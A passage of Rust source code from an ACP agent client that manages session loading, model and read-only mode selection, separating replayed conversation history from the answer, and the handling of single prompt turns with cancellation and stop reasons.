            // Also tells whether a prompt was ever accepted in the session: one that was only
            // allocated (its first question stopped before it was sent) has no conversation.
            let mut history = LoadedHistory::default();
            let mut loaded: Option<(String, Value)> = None;
            if let Some(existing_id) = reopen_id {
                history = LoadedHistory::of(existing_id);
                progress.mark_requested();
                let load_id = writer
                    .send_request(
                        "session/load",
                        json!({
                            "sessionId": existing_id,
                            "cwd": cwd,
                            "mcpServers": mcp_servers,
                        }),
                    )
                    .await?;
                match wait_for_handshake_response_observing(
                    &mut writer,
                    &mut stdout_reader,
                    &mut line_buf,
                    &load_id,
                    &stderr_tail,
                    policy,
                    None,
                    &mut history,
                )
                .await
                {
                    Ok(result) => {
                        let loaded_id = result
                            .get("sessionId")
                            .and_then(Value::as_str)
                            .unwrap_or(existing_id)
                            .to_owned();
                        history.load_answered(&loaded_id);
                        loaded = Some((loaded_id, result));
                    }
                    // Only a rejected load falls back to a fresh session. A transport failure
                    // means this process is unusable, so it is reported instead of reused.
                    Err(error) if !error.is_rejection() || writer.is_poisoned() => {
                        return Err(WaitError::Transport(error.into()));
                    }
                    Err(_) => {}
                }
            }

            // A reopened session restores the model it last used. With Default picked, it is set
            // back to the command's default. When the agent refuses, or never said what its
            // default is, a fresh session starts on it instead of silently keeping another model.
            let mut keep_loaded = loaded.is_some();
            if let Some((loaded_id, loaded_result)) = &loaded
                && model_override.is_none()
            {
                match known_default_model(&config.profile, &cwd) {
                    Some(DefaultModel::Named(default)) => match maybe_select_model(
                        &mut writer,
                        &mut stdout_reader,
                        &mut line_buf,
                        loaded_id,
                        loaded_result,
                        &default,
                        &stderr_tail,
                        policy,
                        None,
                        &mut history,
                    )
                    .await
                    {
                        Ok(()) => {}
                        Err(error) if error.is_rejection() => keep_loaded = false,
                        Err(error) => return Err(error),
                    },
                    Some(DefaultModel::NoChoice) if !has_models(loaded_result) => {}
                    _ => keep_loaded = false,
                }
            }

            let (session_id, session_result, started_fresh) = match loaded {
                Some((loaded_id, result)) if keep_loaded => (loaded_id, result, false),
                _ => {
                    if resume_session_id.is_some() {
                        // Startup committed to a fresh session (the agent cannot reopen sessions,
                        // rejected this one, or would keep another model).
                        progress.mark_replaced(events);
                    }
                    history = LoadedHistory::default();
                    let (created_id, result) = create_new_session(
                        &mut writer,
                        &mut stdout_reader,
                        &mut line_buf,
                        &cwd,
                        &mcp_servers,
                        &stderr_tail,
                        policy,
                        None,
                    )
                    .await
                    // Without a session the agent is of no use, whatever its reason.
                    .map_err(|error| WaitError::Transport(error.into()))?;
                    (created_id, result, true)
                }
            };

            // Default is what a fresh session starts on, before a mode moves it: the same as
            // what the throwaway session says before a session is reopened.
            if started_fresh && model_override.is_none() {
                remember_default_model(&config.profile, &cwd, &session_result);
            }

            // What was reported before the session's answer is in that answer.
            history.config_options = None;
            let mode_answer = maybe_select_read_only_mode(
                &mut writer,
                &mut stdout_reader,
                &mut line_buf,
                &session_id,
                &session_result,
                &stderr_tail,
                policy,
                None,
                &mut history,
            )
            .await?;
            // A mode can come with a model of its own: the options the switch answers with, or
            // reports before its answer, are what the session is on now, and what the model is
            // picked against.
            let reported = history.config_options.take();
            let options_after_mode = mode_answer
                .and_then(|answer| answer.get("configOptions").cloned())
                .or_else(|| {
                    reported
                        .and_then(|(session, options)| (session == session_id).then_some(options))
                });
            let mut after_mode = session_result.clone();
            let mut mode_changed_options = false;
            if let (Some(options), Some(result)) = (options_after_mode, after_mode.as_object_mut())
            {
                result.insert("configOptions".to_owned(), options);
                // An answer that names only the option that changed says nothing about the
                // models: what the session said before stays.
                mode_changed_options = has_models(&after_mode) || !has_models(&session_result);
            }
            let session_result = if mode_changed_options {
                after_mode
            } else {
                session_result
            };

            if let Some(model) = model_override {
                // An agent known to offer no models is never given one: it could bring it back
                // with a reopened session without saying so, and Default would then not be its
                // default. A reopened session may just not repeat its models, so only a fresh
                // one, or what a fresh one of this command said before, counts. That is known
                // here unless the agent refused the throwaway session it was asked with before
                // this one was reopened.
                let offers_none = !has_models(&session_result)
                    && (started_fresh
                        || matches!(
                            known_default_model(&config.profile, &cwd),
                            Some(DefaultModel::NoChoice)
                        ));
                if offers_none {
                    return Err(WaitError::Rejected(format!(
                        "failed to select model {model}: the agent offers no models"
                    )));
                }
                maybe_select_model(
                    &mut writer,
                    &mut stdout_reader,
                    &mut line_buf,
                    &session_id,
                    &session_result,
                    model,
                    &stderr_tail,
                    policy,
                    None,
                    &mut history,
                )
                .await?;
            } else if mode_changed_options
                && let Some(DefaultModel::Named(default)) =
                    known_default_model(&config.profile, &cwd)
            {
                // The mode switch may have moved the session off the default, a fresh one and a
                // reopened one that was set back to it before. Nothing is sent when it is still
                // on it. An agent that refuses keeps the model of its mode.
                match maybe_select_model(
                    &mut writer,
                    &mut stdout_reader,
                    &mut line_buf,
                    &session_id,
                    &session_result,
                    &default,
                    &stderr_tail,
                    policy,
                    None,
                    &mut history,
                )
                .await
                {
                    Ok(()) => {}
                    Err(error) if error.is_rejection() && !writer.is_poisoned() => {}
                    Err(error) => return Err(error),
                }
            }

            settle_history(
                &mut writer,
                &mut stdout_reader,
                &mut line_buf,
                policy,
                None,
                &mut history,
            )
            .await?;
            let awaiting_first_prompt = started_fresh || !history.has_conversation;
            Ok((session_id, awaiting_first_prompt, history, close_supported))
        };
        run_handshake(
            handshake,
            agent,
            resume_session_id,
            &progress,
            events,
            commands,
        )
        .await
    };
    let ((session_id, awaiting_first_prompt, history, close_supported), agent) =
        match handshake_result {
            Ok(started) => started,
            Err(ended) => return ended,
        };

    let _ = events.send(PanelSessionEvent::SessionReady(session_id.clone()));

    Startup::Ready(AcpProcess {
        agent,
        writer,
        stdout: stdout_reader,
        line_buf,
        session_id,
        awaiting_first_prompt,
        take_up: TakeUpWatch::after(history, true),
        close_supported,
    })
}

async fn create_new_session(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    cwd: &str,
    mcp_servers: &Value,
    stderr_tail: &Arc<Mutex<VecDeque<String>>>,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
) -> Result<(String, Value), WaitError> {
    let new_id = writer
        .send_request(
            "session/new",
            json!({
                "cwd": cwd,
                "mcpServers": mcp_servers,
            }),
        )
        .await?;
    let result = wait_for_handshake_response(
        writer,
        stdout,
        line_buf,
        &new_id,
        stderr_tail,
        policy,
        allowed_root,
    )
    .await?;
    let session_id = result
        .get("sessionId")
        .and_then(Value::as_str)
        .map(str::to_owned)
        .ok_or_else(|| WaitError::Transport("ACP agent returned no sessionId".to_owned()))?;
    Ok((session_id, result))
}

async fn wait_for_handshake_response(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    expected_id: &Value,
    stderr_tail: &Arc<Mutex<VecDeque<String>>>,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
) -> Result<Value, WaitError> {
    wait_for_handshake_response_observing(
        writer,
        stdout,
        line_buf,
        expected_id,
        stderr_tail,
        policy,
        allowed_root,
        &mut LoadedHistory::default(),
    )
    .await
}

/// True when a `session/update` notification belongs to `session_id`.
fn is_for_session(params: &Value, session_id: &str) -> bool {
    params.get("sessionId").and_then(Value::as_str) == Some(session_id)
}

/// Like [`wait_for_handshake_response`], and notes in `history` what the agent replays meanwhile.
#[allow(clippy::too_many_arguments)]
async fn wait_for_handshake_response_observing(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    expected_id: &Value,
    stderr_tail: &Arc<Mutex<VecDeque<String>>>,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
    history: &mut LoadedHistory,
) -> Result<Value, WaitError> {
    let deadline = tokio::time::Instant::now() + HANDSHAKE_TIMEOUT;
    loop {
        let line = tokio::time::timeout_at(deadline, read_bounded_line(stdout, line_buf))
            .await
            .map_err(|_| WaitError::Transport("ACP agent timed out during startup".to_owned()))?
            .map_err(|error| {
                WaitError::Transport(format!("failed reading from ACP agent: {error}"))
            })?;
        let Some(line) = line else {
            let tail = stderr_tail
                .lock()
                .ok()
                .and_then(|lines| lines.back().cloned());
            return Err(WaitError::Transport(
                tail.unwrap_or_else(|| "ACP agent exited during startup".to_owned()),
            ));
        };
        match parse_incoming(&line) {
            Some(IncomingMessage::Response { id, result, error }) if &id == expected_id => {
                if let Some(error) = error {
                    return Err(WaitError::Rejected(error.message));
                }
                return Ok(result.unwrap_or(Value::Null));
            }
            Some(IncomingMessage::MalformedResponse { id }) if &id == expected_id => {
                return Err(WaitError::Transport(
                    "the ACP agent sent a malformed response".to_owned(),
                ));
            }
            Some(IncomingMessage::Request { id, method, params }) => {
                handle_agent_request(writer, id, &method, &params, policy, allowed_root, false)
                    .await
                    .map_err(WaitError::Transport)?;
            }
            Some(IncomingMessage::Notification { method, params })
                if method == "session/update" =>
            {
                history.note_config(&params);
                history.observe(&params);
            }
            _ => {}
        }
    }
}

/// Reads on after a session was loaded until its agent sends no more history, right before the
/// first question is written: whatever comes until then cannot be the answer.
async fn settle_history(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
    history: &mut LoadedHistory,
) -> Result<(), WaitError> {
    if history.session.is_none() {
        return Ok(());
    }
    let mut last_seen = tokio::time::Instant::now();
    let limit = last_seen + HISTORY_LIMIT;
    loop {
        let quiet = if history.late || history.is_unfinished() {
            DOUBTFUL_HISTORY_QUIET
        } else {
            HISTORY_QUIET
        };
        let deadline = limit.min(last_seen + quiet);
        // Asked here too: an agent that never pauses would not let the read time out.
        if tokio::time::Instant::now() >= deadline {
            history.still_coming = deadline == limit;
            return Ok(());
        }
        let line =
            match tokio::time::timeout_at(deadline, read_bounded_line(stdout, line_buf)).await {
                Err(_) => continue,
                Ok(Ok(Some(line))) => line,
                // The question finds the agent gone, and says why.
                Ok(Ok(None)) => return Ok(()),
                Ok(Err(error)) => {
                    return Err(WaitError::Transport(format!(
                        "failed reading from ACP agent: {error}"
                    )));
                }
            };
        match parse_incoming(&line) {
            Some(IncomingMessage::Request { id, method, params }) => {
                handle_agent_request(writer, id, &method, &params, policy, allowed_root, false)
                    .await
                    .map_err(WaitError::Transport)?;
            }
            Some(IncomingMessage::Notification { method, params })
                if method == "session/update" && history.observe(&params) =>
            {
                last_seen = tokio::time::Instant::now();
            }
            _ => {}
        }
    }
}

pub(crate) async fn run_actor(
    config: PanelSessionConfig,
    mut commands: mpsc::UnboundedReceiver<SessionCommand>,
) {
    let mut active_session_id = config
        .resume_session_id
        .clone()
        .filter(|id| !id.trim().is_empty());
    let mut process: Option<AcpProcess> = None;

    while let Some(command) = commands.recv().await {
        match command {
            SessionCommand::Ask {
                prompt,
                fresh_prompt,
                events,
                done,
                cancel,
            } => {
                let pending = if cancel.load(std::sync::atomic::Ordering::SeqCst) {
                    PendingCancel::Interrupt
                } else {
                    drain_queued_cancel(&mut commands, active_session_id.as_deref())
                };
                if !matches!(pending, PendingCancel::None) {
                    let should_exit = matches!(pending, PendingCancel::Shutdown);
                    let _ = events.send(PanelSessionEvent::TurnInterrupted);
                    if should_exit && let Some(proc) = process.take() {
                        proc.shutdown().await;
                    }
                    let outcome = PanelTurnOutcome::interrupted(String::new());
                    settle_turn(outcome, &mut active_session_id, &events, done);
                    if should_exit {
                        break;
                    }
                    continue;
                }

                if let Some(ended) = process.take_if(|proc| proc.agent.has_ended()) {
                    ended.discard().await;
                }
                if process.is_none() {
                    let saved = resumable_session(&mut active_session_id, &events);
                    match spawn_and_initialize(
                        &config,
                        saved.as_deref(),
                        &events,
                        &mut commands,
                        AcpPermissionPolicy::PanelReadOnly,
                    )
                    .await
                    {
                        Startup::Ready(spawned) => {
                            active_session_id = Some(spawned.session_id.clone());
                            process = Some(spawned);
                        }
                        Startup::Ended {
                            outcome,
                            forget_session,
                            should_exit,
                        } => {
                            if forget_session {
                                active_session_id = None;
                            }
                            settle_turn(outcome, &mut active_session_id, &events, done);
                            if should_exit {
                                break;
                            }
                            continue;
                        }
                    }
                }

                let proc = process.as_mut().expect("process initialized above");
                let turn_prompt = if !proc.awaiting_first_prompt {
                    prompt
                } else if config.system_prompt.is_empty() {
                    fresh_prompt
                } else {
                    format!("{}\n\n{fresh_prompt}", config.system_prompt)
                };
                let (outcome, keep_process, should_exit) = run_single_turn(
                    proc,
                    &turn_prompt,
                    &events,
                    &mut commands,
                    AcpPermissionPolicy::PanelReadOnly,
                    None,
                    false,
                    None,
                )
                .await;
                let turn_accepted = matches!(outcome, PanelTurnOutcome::Completed { .. })
                    || matches!(
                        outcome,
                        PanelTurnOutcome::Interrupted {
                            ref partial_text,
                            ..
                        } if !partial_text.is_empty()
                    );
                if turn_accepted {
                    proc.awaiting_first_prompt = false;
                }
                if let Some(id) = outcome.session_id() {
                    active_session_id = Some(id.to_owned());
                }
                // A poisoned writer may have left a partial frame on stdin: never reuse it.
                let keep_process = keep_process && !proc.writer.is_poisoned();
                if !keep_process && let Some(dead) = process.take() {
                    if should_exit {
                        dead.shutdown().await;
                    } else {
                        dead.discard().await;
                    }
                }
                settle_turn(outcome, &mut active_session_id, &events, done);
                if should_exit {
                    break;
                }
            }
            SessionCommand::Interrupt => {}
            SessionCommand::Shutdown => {
                if let Some(proc) = process.take() {
                    proc.shutdown().await;
                }
                break;
            }
        }
    }

    if let Some(proc) = process.take() {
        proc.shutdown().await;
    }
}

/// The outcome of a turn the user stopped, with `TurnInterrupted` sent to the panel.
fn stopped_turn(
    partial_text: String,
    session_id: &str,
    events: &mpsc::UnboundedSender<PanelSessionEvent>,
    keep_process: bool,
) -> (PanelTurnOutcome, bool, bool) {
    let _ = events.send(PanelSessionEvent::TurnInterrupted);
    (
        PanelTurnOutcome::Interrupted {
            partial_text,
            session_id: Some(session_id.to_owned()),
        },
        keep_process,
        false,
    )
}

/// The outcome of a failed turn, with `TurnFailed` sent to the panel.
fn failed_turn(
    message: String,
    session_id: &str,
    events: &mpsc::UnboundedSender<PanelSessionEvent>,
    keep_process: bool,
) -> (PanelTurnOutcome, bool, bool) {
    let _ = events.send(PanelSessionEvent::TurnFailed(message.clone()));
    (
        PanelTurnOutcome::Failed {
            message,
            session_id: Some(session_id.to_owned()),
        },
        keep_process,
        false,
    )
}

/// The kind of a `session/update`.
fn update_kind(params: &Value) -> Option<&str> {
    params
        .pointer("/update/sessionUpdate")
        .and_then(Value::as_str)
}

/// The text of a message chunk, `None` when it carries something else.
fn chunk_text(params: &Value) -> Option<&str> {
    params
        .pointer("/update/content")
        .filter(|content| content.get("type").and_then(Value::as_str) == Some("text"))
        .and_then(|content| content.get("text"))
        .and_then(Value::as_str)
}

/// What the agent replayed of a loaded session before the first question was written. ACP has it
/// replay the whole conversation before it answers `session/load`; an agent that does not wait for
/// its own notifications can send a part, or all of it, after that answer.
#[derive(Default)]
struct LoadedHistory {
    /// `None` for a session that was not loaded: it has no history.
    session: Option<String>,
    load_answered: bool,
    /// Some of it came after the answer to `session/load`.
    late: bool,
    /// It was still coming when the question had to go out ([`HISTORY_LIMIT`]).
    still_coming: bool,
    /// It holds a message of the conversation.
    has_conversation: bool,
    last: Option<HistoryItem>,
    /// The `messageId` of the agent's last message: a later chunk with it goes on with that one.
    last_message_id: Option<String>,
    /// The tool calls in it: only history updates one of them.
    tool_calls: HashSet<String>,
    /// The options a session reported last during the start, all of them as ACP asks for, with
    /// the id of that session. Also for one that was not loaded.
    config_options: Option<(String, Value)>,
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum HistoryItem {
    Question,
    /// A thought or a tool call.
    Work,
    Answer,
}

impl LoadedHistory {
    fn of(session: &str) -> Self {
        Self {
            session: Some(session.to_owned()),
            ..Self::default()
        }
    }

    /// The agent answered `session/load`, and named the session `session`.
    fn load_answered(&mut self, session: &str) {
        self.session = Some(session.to_owned());
        self.load_answered = true;
    }

    fn note_config(&mut self, params: &Value) {
        if update_kind(params) != Some("config_option_update") {
            return;
        }
        let session = params.get("sessionId").and_then(Value::as_str);
        let options = params.pointer("/update/configOptions");
        if let (Some(session), Some(options)) = (session, options) {
            self.config_options = Some((session.to_owned(), options.clone()));
        }
    }

    /// Takes in `params`, a `session/update` that came before the first question. Returns whether
    /// it is part of the conversation.
    fn observe(&mut self, params: &Value) -> bool {
        let Some(session) = &self.session else {
            return false;
        };
        if !is_for_session(params, session) {
            return false;
        }
        let id = |name: &str| {
            params
                .pointer(&format!("/update/{name}"))
                .and_then(Value::as_str)
                .map(str::to_owned)
        };
        let item = match update_kind(params) {
            // An empty chunk is no message.
            Some("user_message_chunk")
                if chunk_text(params).is_some_and(|text| text.trim().is_empty()) =>
            {
                return false;
            }
            Some("user_message_chunk") => {
                self.last_message_id = None;
                HistoryItem::Question
            }
            Some(kind @ ("agent_message_chunk" | "agent_thought_chunk")) => {
                self.last_message_id = id("messageId");
                if kind == "agent_message_chunk" {
                    HistoryItem::Answer
                } else {
                    HistoryItem::Work
                }
            }
            Some("tool_call" | "tool_call_update") => {
                self.tool_calls.extend(id("toolCallId"));
                HistoryItem::Work
            }
            _ => return false,
        };
        self.late |= self.load_answered;
        // An agent may greet the user in a session it just opened; a conversation starts with
        // the user.
        self.has_conversation |=
            item == HistoryItem::Question || (item == HistoryItem::Answer && !self.load_answered);
        self.last = Some(item);
        true
    }

    /// It does not end with an answer. That alone does not show that more comes: a turn the user
    /// stopped ends like that too.
    fn is_unfinished(&self) -> bool {
        matches!(self.last, Some(HistoryItem::Question | HistoryItem::Work))
    }

    /// The agent sends its history late, and has not come to its end.
    fn goes_on(&self) -> bool {
        self.still_coming || (self.late && self.is_unfinished())
    }

    /// Whether `params`, an update that came after the question was written, goes on with a
    /// message or a tool call of the history.
    fn continues_with(&self, params: &Value) -> bool {
        let id = |name: &str| {
            params
                .pointer(&format!("/update/{name}"))
                .and_then(Value::as_str)
        };
        match update_kind(params) {
            Some("agent_message_chunk" | "agent_thought_chunk") => {
                id("messageId").is_some_and(|id| self.last_message_id.as_deref() == Some(id))
            }
            Some("tool_call_update") => {
                id("toolCallId").is_some_and(|id| self.tool_calls.contains(id))
            }
            _ => false,
        }
    }
}

/// True when a `session/update` shows the agent at work on a question: its answer, thoughts,
/// tool calls or plan. Others, such as the commands it offers, may come before it reads one.
fn is_turn_update(params: &Value) -> bool {
    matches!(
        update_kind(params),
        Some(
            "agent_message_chunk"
                | "agent_thought_chunk"
                | "tool_call"
                | "tool_call_update"
                | "plan"
        )
    )
}

/// Tells an agent's work on the prompt from the conversation of a loaded session that the agent
/// replays late. ACP has it replay that conversation before it answers `session/load`, where the
/// handshake reads it. An agent that replays it after that answer sends it after the prompt was
/// written, and a conversation starts with the user's side of a turn. So once the user's side of a
/// turn that does not carry this prompt came before any work, no update counts as work on the
/// prompt, and none is part of the answer until a request shows the agent at work: the history
/// that follows cannot be told from the answer. The reply to `session/prompt` and the agent's
/// requests still count. A user message of the agent's own before its work is taken for history
/// too. A new session has no conversation to replay, and one is over once the agent is at work on a
/// prompt.
///
/// The answer to `session/load` can also overtake only the rest of a replay, which then need not
/// start with the user's side of a turn. [`settle_history`] reads what follows that answer before
/// the prompt is written, and [`LoadedHistory`] tells whether the replay goes on after that: its
/// late part ended without an answer, or an update goes on with a message or tool call of it. A
/// rest that comes only later and shows neither is not told apart: an agent that is just answering
/// after a turn the user stopped looks the same.
///
/// In the panel an echo of the prompt also ends the replay: what follows it is the answer. Not for
/// a message action, whose prompt can be in the history word for word (a wakeup's text).
struct TakeUpWatch {
    /// The session was opened with `session/load`, and the agent has not worked on a prompt since:
    /// it may still replay the conversation.
    history_may_come: bool,
    /// An echo of the prompt ends a replay (the panel).
    echo_ends_replay: bool,
    /// The text of the user's side of a turn that the agent sent since its last work, without
    /// its whitespace.
    user_turn: Option<String>,
    /// The agent may be replaying the session's conversation.
    replaying: bool,
    /// What it replayed before the first prompt was written.
    history: LoadedHistory,
}

impl TakeUpWatch {
    #[cfg(test)]
    fn new(history_may_come: bool, echo_ends_replay: bool) -> Self {
        Self {
            history_may_come,
            echo_ends_replay,
            user_turn: None,
            replaying: false,
            history: LoadedHistory::default(),
        }
    }

    /// For a session that was opened with `history`.
    fn after(history: LoadedHistory, echo_ends_replay: bool) -> Self {
        Self {
            replaying: history.goes_on(),
            history_may_come: history.session.is_some(),
            echo_ends_replay,
            user_turn: None,
            history,
        }
    }

    /// The agent is at work on the prompt: what comes from now on is no history.
    fn at_work(&mut self) {
        self.history_may_come = false;
        self.replaying = false;
        self.user_turn = None;
        self.history = LoadedHistory::default();
    }

    /// The agent replied that it stopped its work on `prompt`. It may not have read that yet, so
    /// its history can still come with the next prompt, unless it echoed this one.
    fn stopped(&mut self, prompt: &str) {
        if self
            .user_turn
            .as_ref()
            .is_some_and(|turn| echoes(turn, prompt))
        {
            self.at_work();
        }
    }

    /// Whether `params`, a `session/update` of the turn's session, shows the agent at work on
    /// `prompt`.
    fn shows_work(&mut self, params: &Value, prompt: &str) -> bool {
        if !self.history_may_come {
            return is_turn_update(params);
        }
        if self.replaying && !self.echo_ends_replay {
            return false;
        }
        if update_kind(params) == Some("user_message_chunk") {
            let text = chunk_text(params);
            // An empty chunk is no message. Other content than text starts the user's side of a
            // turn but adds nothing to compare: the prompt is one text block, so a turn is its
            // echo by its text alone.
            if text.is_none_or(|text| !text.trim().is_empty()) {
                let turn = self.user_turn.get_or_insert_with(String::new);
                turn.extend(without_whitespace(text.unwrap_or_default()));
                if self.replaying && echoes(turn, prompt) {
                    self.at_work();
                }
            }
            return false;
        }
        if !is_turn_update(params) {
            return false;
        }
        match self.user_turn.take() {
            Some(user_turn) if !echoes(&user_turn, prompt) => self.replaying = true,
            None if self.history.continues_with(params) => self.replaying = true,
            _ if !self.replaying => self.at_work(),
            _ => {}
        }
        !self.replaying
    }
}

/// Whether the user's side of a turn, `user_turn` without its whitespace, echoes `prompt`: it
/// carries the prompt, also with context the agent added. Whitespace is not compared at all,
/// because where the agent split the echo may stand for a line break it dropped or for nothing.
fn echoes(user_turn: &str, prompt: &str) -> bool {
    let prompt: String = without_whitespace(prompt).collect();
    if prompt.is_empty() {
        user_turn.is_empty()
    } else {
        user_turn.contains(&prompt)
    }
}

fn without_whitespace(text: &str) -> impl Iterator<Item = char> + '_ {
    text.chars().filter(|c| !c.is_whitespace())
}

/// True for a request an agent makes only while it works on a question: a permission for a tool
/// call, or the client's files (`fs/*`) or terminals (`terminal/*`). This client offers neither and
/// refuses those, but the agent asked for them at work on the prompt.
fn is_turn_request(method: &str) -> bool {
    method == "session/request_permission"
        || method.starts_with("fs/")
        || method.starts_with("terminal/")
}

/// Sends [`RunUpdate::PromptSent`] the first time it is called.
fn report_prompt_taken(prompt_sent: &mut Option<&mpsc::UnboundedSender<RunUpdate>>) {
    if let Some(updates) = prompt_sent.take() {
        let _ = updates.send(RunUpdate::PromptSent);
    }
}

/// `prompt_sent` hears [`RunUpdate::PromptSent`] once the agent took up the prompt: it answered
/// `session/prompt` without an error, or reported work on it ([`TakeUpWatch`]), asked a permission
/// for it or asked for the client's files or terminals first.
/// A prompt that was only written, and that the agent then failed or rejected, is not reported.
/// Only a message action passes it; the panel, which passes `None`, needs no such report.
/// Either way, history of a loaded session that the agent replays late is neither streamed nor
/// part of the answer. A panel turn that ends without anything told from it fails and says so.
#[allow(clippy::too_many_arguments)]
async fn run_single_turn(
    proc: &mut AcpProcess,
    prompt: &str,
    events: &mpsc::UnboundedSender<PanelSessionEvent>,
    commands: &mut mpsc::UnboundedReceiver<SessionCommand>,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
    allow_wakeups: bool,
    mut prompt_sent: Option<&mpsc::UnboundedSender<RunUpdate>>,
) -> (PanelTurnOutcome, bool, bool) {
    let prompt_id = match proc
        .writer
        .send_request_cancellable(
            "session/prompt",
            json!({
                "sessionId": proc.session_id,
                "prompt": [{
                    "type": "text",
                    "text": prompt,
                }],
            }),
            commands,
            Some(&proc.session_id),
        )
        .await
    {
        // Written is not yet taken: the agent may still fail or refuse it.
        Ok(id) => id,
        Err(WriteInterrupt::Interrupted { should_exit }) => {
            let _ = events.send(PanelSessionEvent::TurnInterrupted);
            return (
                PanelTurnOutcome::Interrupted {
                    partial_text: String::new(),
                    session_id: Some(proc.session_id.clone()),
                },
                // Nothing of the question was sent unless the writer says so (`is_poisoned`).
                !should_exit,
                should_exit,
            );
        }
        Err(WriteInterrupt::Failed(message)) => {
            return (
                PanelTurnOutcome::Failed {
                    message,
                    session_id: Some(proc.session_id.clone()),
                },
                false,
                false,
            );
        }
    };

    let mut turn = TurnReader::default();
    let mut streamed_text = String::new();
    let mut emitted_thinking = false;
    let mut saw_tool_since_text = false;
    let mut saw_update = false;
    let in_panel = prompt_sent.is_none();
    let mut interrupt_requested = false;
    let mut cancel_sent = false;
    let mut interrupt_deadline: Option<tokio::time::Instant> = None;

    loop {
        // Stop was asked (now, or while a reply was being written): tell the agent once.
        if interrupt_requested && !cancel_sent {
            cancel_sent = true;
            if proc
                .writer
                .send_notification_with_timeout(
                    "session/cancel",
                    json!({ "sessionId": proc.session_id }),
                    interrupt_write_limit(interrupt_deadline),
                )
                .await
                .is_err()
            {
                return stopped_turn(streamed_text, &proc.session_id, events, false);
            }
        }

        let sleep_until = async {
            match interrupt_deadline {
                Some(deadline) => tokio::time::sleep_until(deadline).await,
                None => std::future::pending::<()>().await,
            }
        };

        tokio::select! {
            _ = sleep_until => {
                return stopped_turn(streamed_text, &proc.session_id, events, false);
            }
            command = commands.recv() => {
                match command {
                    Some(SessionCommand::Interrupt) => {
                        if !interrupt_requested {
                            interrupt_requested = true;
                            interrupt_deadline = Some(tokio::time::Instant::now() + INTERRUPT_GRACE);
                        }
                    }
                    Some(SessionCommand::Shutdown) | None => {
                        return (
                            PanelTurnOutcome::Interrupted {
                                partial_text: streamed_text,
                                session_id: Some(proc.session_id.clone()),
                            },
                            false,
                            true,
                        );
                    }
                    Some(SessionCommand::Ask { done, .. }) => {
                        let _ = done.send(PanelTurnOutcome::Failed {
                            message: "another question is already running".to_owned(),
                            session_id: Some(proc.session_id.clone()),
                        });
                    }
                }
            }
            line = turn.next_line(&mut proc.stdout, &mut proc.line_buf) => {
                match line {
                    Ok(Some(line)) => {
                        let Some(message) = parse_incoming(&line) else {
                            continue;
                        };
                        match message {
                            IncomingMessage::MalformedResponse { id } if id == prompt_id => {
                                if interrupt_requested {
                                    return stopped_turn(streamed_text, &proc.session_id, events, false);
                                }
                                return failed_turn(
                                    "The agent sent a malformed answer to the question.".to_owned(),
                                    &proc.session_id,
                                    events,
                                    false,
                                );
                            }
                            IncomingMessage::Response { id, result, error } if id == prompt_id => {
                                if let Some(error) = error {
                                    if interrupt_requested {
                                        return stopped_turn(streamed_text, &proc.session_id, events, true);
                                    }
                                    // If updates were already streamed before the error, discard
                                    // the process so we never guess whether initial context stuck.
                                    let keep_process = !saw_update;
                                    return failed_turn(error.message, &proc.session_id, events, keep_process);
                                }
                                // An answer, whatever it says, means the agent had the prompt.
                                report_prompt_taken(&mut prompt_sent);
                                let stop_reason = result
                                    .as_ref()
                                    .and_then(|val| val.get("stopReason"))
                                    .and_then(Value::as_str);
                                let replaying = proc.take_up.replaying;
                                if stop_reason == Some("cancelled") {
                                    proc.take_up.stopped(prompt);
                                } else {
                                    proc.take_up.at_work();
                                }
                                match stop_reason {
                                    Some("cancelled") => {
                                        return stopped_turn(streamed_text, &proc.session_id, events, true);
                                    }
                                    Some("refusal") => {
                                        return failed_turn(
                                            "The agent refused the request.".to_owned(),
                                            &proc.session_id,
                                            events,
                                            true,
                                        );
                                    }
                                    Some(reason @ ("max_tokens" | "max_turn_requests"))
                                        if streamed_text.trim().is_empty() =>
                                    {
                                        return failed_turn(
                                            format!("The agent stopped early ({reason})."),
                                            &proc.session_id,
                                            events,
                                            true,
                                        );
                                    }
                                    // Nothing after the history was told from it. Not an empty
                                    // answer: the agent may have given one.
                                    Some("end_turn") if in_panel && replaying => {
                                        return failed_turn(
                                            "The agent sent its earlier conversation again, and its answer could not be told from it. Ask again.".to_owned(),
                                            &proc.session_id,
                                            events,
                                            true,
                                        );
                                    }
                                    Some("end_turn" | "max_tokens" | "max_turn_requests") => {
                                        // An action did its work all the same: failing it would
                                        // invite to run it twice.
                                        if replaying && streamed_text.is_empty() {
                                            streamed_text = "The agent finished, but its answer could not be told from the old conversation, which it sent again. Open the session to read it.".to_owned();
                                        }
                                        let _ = events.send(PanelSessionEvent::TurnCompleted {
                                            final_text: streamed_text.clone(),
                                        });
                                        return (
                                            PanelTurnOutcome::Completed {
                                                final_text: streamed_text,
                                                session_id: Some(proc.session_id.clone()),
                                            },
                                            true,
                                            false,
                                        );
                                    }
                                    // Not an answer ACP defines: the turn did not end as the
                                    // protocol says, so neither it nor the process is trusted.
                                    other => {
                                        if interrupt_requested {
                                            return stopped_turn(streamed_text, &proc.session_id, events, false);
                                        }
                                        let message = match other {
                                            Some(reason) => format!(
                                                "The agent ended the turn with an unknown stop reason ({reason})."
                                            ),
                                            None => "The agent ended the turn without a stop reason.".to_owned(),
                                        };
                                        return failed_turn(message, &proc.session_id, events, false);
                                    }
                                }
                            }
                            IncomingMessage::Request { id, method, params } => {
                                // After `session/cancel`, ACP requires every pending permission
                                // request to be answered `cancelled`, never with a grant. One for
                                // another session is not part of this question either.
                                let cancel_permission = method == "session/request_permission"
                                    && (interrupt_requested
                                        || !is_for_session(&params, &proc.session_id));
                                // A tool call of this session asks first, or uses the client's
                                // files or terminals: the agent works on the prompt.
                                if is_turn_request(&method)
                                    && is_for_session(&params, &proc.session_id)
                                {
                                    report_prompt_taken(&mut prompt_sent);
                                    proc.take_up.at_work();
